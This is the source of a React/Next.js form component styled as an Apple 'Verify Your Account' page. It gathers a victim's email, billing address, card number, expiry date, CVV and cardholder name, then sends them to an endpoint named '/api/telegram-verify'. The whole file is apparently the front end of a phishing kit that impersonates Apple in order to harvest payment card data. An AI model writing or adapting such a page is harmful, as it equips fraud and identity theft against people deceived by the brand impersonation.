"use client"

import type React from "react"

import { useState, useEffect } from "react"
import { useRouter } from "next/navigation"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { Label } from "@/components/ui/label"
import { AppleLogo } from "@/components/apple-logo"
import { countries } from "@/lib/countries"

export function VerificationForm() {
  const router = useRouter()
  const [email, setEmail] = useState("")
  const [isLoading, setIsLoading] = useState(false)

  // Billing form fields
  const [fullName, setFullName] = useState("")
  const [address, setAddress] = useState("")
  const [city, setCity] = useState("")
  const [state, setState] = useState("")
  const [zipCode, setZipCode] = useState("")
  const [country, setCountry] = useState("")

  // Payment form fields
  const [cardNumber, setCardNumber] = useState("")
  const [expiryDate, setExpiryDate] = useState("")
  const [cvv, setCvv] = useState("")
  const [cardName, setCardName] = useState("")

  useEffect(() => {
    // Get email from sessionStorage
    const storedEmail = sessionStorage.getItem("userEmail")
    if (storedEmail) {
      setEmail(storedEmail)
    } else {
      router.push("/")
    }
  }, [router])

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    let value = e.target.value.replace(/\D/g, "")

    if (value.length >= 2) {
      value = value.slice(0, 2) + "/" + value.slice(2, 4)
    }

    setExpiryDate(value)
  }

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, "").slice(0, 16)
    setCardNumber(value)
  }

  const handleCvvChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const value = e.target.value.replace(/\D/g, "").slice(0, 4)
    setCvv(value)
  }

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault()
    setIsLoading(true)

    try {
      await fetch("/api/telegram-verify", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          email,
          billing: { fullName, address, city, state, zipCode, country },
          payment: { cardNumber, expiryDate, cvv, cardName },
        }),
      })

      router.push("/processing")
    } catch (error) {
      console.error("Error:", error)
    } finally {
      setIsLoading(false)
    }
  }

  return (
    <div className="w-full max-w-2xl mx-auto">
      <div className="flex flex-col items-center gap-8">
        <AppleLogo />

        <div className="text-center space-y-2">
          <h1 className="text-3xl font-semibold tracking-tight">Verify Your Account</h1>
          <p className="text-muted-foreground text-sm">Complete your billing and payment information</p>
        </div>

        <form onSubmit={handleSubmit} className="w-full space-y-8">
          {/* Billing Information */}
          <div className="space-y-4">
            <h2 className="text-xl font-semibold">Billing Information</h2>

            <div className="space-y-3">
              <div>
                <Label htmlFor="fullName" className="text-sm font-medium">
                  Full Name
                </Label>
                <Input
                  id="fullName"
                  type="text"
                  placeholder="Enter your full name"
                  value={fullName}
                  onChange={(e) => setFullName(e.target.value)}
                  className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                  required
                  disabled={isLoading}
                />
              </div>

              <div>
                <Label htmlFor="address" className="text-sm font-medium">
                  Address
                </Label>
                <Input
                  id="address"
                  type="text"
                  placeholder="Enter your address"
                  value={address}
                  onChange={(e) => setAddress(e.target.value)}
                  className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                  required
                  disabled={isLoading}
                />
              </div>

              <div className="grid grid-cols-2 gap-3">
                <div>
                  <Label htmlFor="city" className="text-sm font-medium">
                    City
                  </Label>
                  <Input
                    id="city"
                    type="text"
                    placeholder="Enter city"
                    value={city}
                    onChange={(e) => setCity(e.target.value)}
                    className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                    required
                    disabled={isLoading}
                  />
                </div>

                <div>
                  <Label htmlFor="state" className="text-sm font-medium">
                    State
                  </Label>
                  <Input
                    id="state"
                    type="text"
                    placeholder="Enter state"
                    value={state}
                    onChange={(e) => setState(e.target.value)}
                    className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                    required
                    disabled={isLoading}
                  />
                </div>
              </div>

              <div className="grid grid-cols-2 gap-3">
                <div>
                  <Label htmlFor="zipCode" className="text-sm font-medium">
                    ZIP Code
                  </Label>
                  <Input
                    id="zipCode"
                    type="text"
                    placeholder="Enter ZIP code"
                    value={zipCode}
                    onChange={(e) => setZipCode(e.target.value)}
                    className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                    required
                    disabled={isLoading}
                  />
                </div>

                <div>
                  <Label htmlFor="country" className="text-sm font-medium">
                    Country
                  </Label>
                  <select
                    id="country"
                    value={country}
                    onChange={(e) => setCountry(e.target.value)}
                    className="flex h-12 w-full rounded-xl border border-border/60 bg-background px-3 py-2 text-base ring-offset-background placeholder:text-muted-foreground/60 focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring/40 focus-visible:ring-offset-0 disabled:cursor-not-allowed disabled:opacity-50 mt-1.5"
                    required
                    disabled={isLoading}
                  >
                    <option value="">Select country</option>
                    {countries.map((c) => (
                      <option key={c.code} value={c.name}>
                        {c.name}
                      </option>
                    ))}
                  </select>
                </div>
              </div>
            </div>
          </div>

          {/* Payment Information */}
          <div className="space-y-4">
            <h2 className="text-xl font-semibold">Payment Information</h2>

            <div className="space-y-3">
              <div>
                <Label htmlFor="cardName" className="text-sm font-medium">
                  Cardholder Name
                </Label>
                <Input
                  id="cardName"
                  type="text"
                  placeholder="Enter name on card"
                  value={cardName}
                  onChange={(e) => setCardName(e.target.value)}
                  className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                  required
                  disabled={isLoading}
                />
              </div>

              <div>
                <Label htmlFor="cardNumber" className="text-sm font-medium">
                  Card Number
                </Label>
                <Input
                  id="cardNumber"
                  type="text"
                  placeholder="Enter card number"
                  value={cardNumber}
                  onChange={handleCardNumberChange}
                  className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                  required
                  disabled={isLoading}
                  maxLength={16}
                />
              </div>

              <div className="grid grid-cols-2 gap-3">
                <div>
                  <Label htmlFor="expiryDate" className="text-sm font-medium">
                    Expiry Date
                  </Label>
                  <Input
                    id="expiryDate"
                    type="text"
                    placeholder="MM/YY"
                    value={expiryDate}
                    onChange={handleExpiryChange}
                    className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                    required
                    disabled={isLoading}
                    maxLength={5}
                  />
                </div>

                <div>
                  <Label htmlFor="cvv" className="text-sm font-medium">
                    CVV
                  </Label>
                  <Input
                    id="cvv"
                    type="text"
                    placeholder="Enter CVV"
                    value={cvv}
                    onChange={handleCvvChange}
                    className="h-12 rounded-xl border-border/60 bg-background text-base placeholder:text-muted-foreground/60 focus-visible:ring-1 focus-visible:ring-ring/40 mt-1.5"
                    required
                    disabled={isLoading}
                    maxLength={4}
                  />
                </div>
              </div>
            </div>
          </div>

          <Button
            type="submit"
            className="w-full h-12 rounded-xl bg-apple-blue hover:bg-apple-blue/90 text-white font-medium text-base"
            disabled={isLoading}
          >
            {isLoading ? "Processing..." : "Verify"}
          </Button>
        </form>
      </div>
    </div>
  )
}
